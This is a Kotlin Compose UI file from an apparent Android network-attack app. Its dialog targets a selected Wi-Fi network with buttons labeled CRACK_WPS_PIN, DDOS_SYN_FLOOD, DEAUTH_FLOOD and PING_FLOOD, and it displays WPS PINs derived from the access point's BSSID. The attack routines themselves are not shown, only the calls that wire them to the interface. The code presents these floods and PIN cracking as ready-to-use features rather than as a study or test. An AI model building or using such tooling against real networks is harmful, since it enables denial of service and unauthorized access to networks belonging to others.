package com.wilink.net.ui

import androidx.compose.foundation.background
import androidx.compose.foundation.border
import androidx.compose.foundation.clickable
import androidx.compose.foundation.layout.*
import androidx.compose.foundation.rememberScrollState
import androidx.compose.foundation.verticalScroll
import androidx.compose.material3.Text
import androidx.compose.runtime.*
import androidx.compose.ui.Modifier
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import androidx.compose.ui.window.Dialog
import com.wilink.net.*
import kotlinx.coroutines.Job
import kotlinx.coroutines.launch

@Composable
fun NetDialog(n: Net, root: RootShell, attacks: NetAttacks, onClose: () -> Unit) {
    val scope = rememberCoroutineScope()
    var log by remember { mutableStateOf(listOf("> target locked")) }
    var job by remember { mutableStateOf<Job?>(null) }
    val pusher = remember { WpsPusher(root) }

    fun fire(label: String, block: suspend () -> Unit) {
        job?.cancel()
        log = listOf("> $label")
        job = scope.launch {
            runCatching { block() }.onFailure { log = log + "! ${it.message}" }
        }
    }

    Dialog(onDismissRequest = onClose) {
        Column(Modifier.background(Bg).border(1.dp, Green).padding(14.dp)
            .verticalScroll(rememberScrollState())) {

            Text(n.ssid, style = TermStyle)
            Text("${n.bssid} ${n.vendor} ${n.notes.joinToString(",")}",
                style = TermStyle.copy(color = GreenDim, fontSize = 11.sp))

            if (n.wps) {
                Spacer(Modifier.height(8.dp))
                Text("derived: " + runCatching { WpsDeriver.computePin(n.bssid) }.getOrDefault("-"),
                    style = TermStyle.copy(color = Amber))
                Text("dlink : " + runCatching { WpsDeriver.dlinkPin(n.bssid) }.getOrDefault("-"),
                    style = TermStyle.copy(color = Amber, fontSize = 11.sp))
            }
            Spacer(Modifier.height(10.dp))

            TButton("CRACK_WPS_PIN") {
                if (!pusher.available()) { log = listOf("! root required"); return@TButton }
                fire("crack ${n.ssid}") {
                    val pin = pusher.crack(n.bssid) { p, i -> log = log + "[$i] $p" }
                    log = log + if (pin != null) "OK PIN=$pin" else "FAILED"
                }
            }
            Spacer(Modifier.height(6.dp))
            TButton("DDOS_SYN_FLOOD") { fire("syn flood") { attacks.synFlood(attacks.currentIp().substringBeforeLast(".") + ".1", 80) { log = log + it } } }
            Spacer(Modifier.height(6.dp))
            TButton("DEAUTH_FLOOD") { fire("deauth") { attacks.deauth(n.bssid, "wlan0") { log = log + it } } }
            Spacer(Modifier.height(6.dp))
            TButton("PING_FLOOD") {
                fire("ping flood") { attacks.pingFlood(attacks.currentIp().substringBeforeLast(".") + ".1") { log = log + it } }
            }
            Spacer(Modifier.height(6.dp))
            TButton("STOP") { job?.cancel(); log = log + "> stopped" }

            Spacer(Modifier.height(10.dp))
            Box(Modifier.fillMaxWidth().height(150.dp).border(1.dp, GreenDim).padding(6.dp)) {
                LogPane(log)
            }
            Spacer(Modifier.height(10.dp))
            Text("[ CLOSE ]", style = TermStyle,
                modifier = Modifier.clickableClose(onClose))
        }
    }
}

private fun Modifier.clickableClose(b: () -> Unit) = this.clickable { b() }
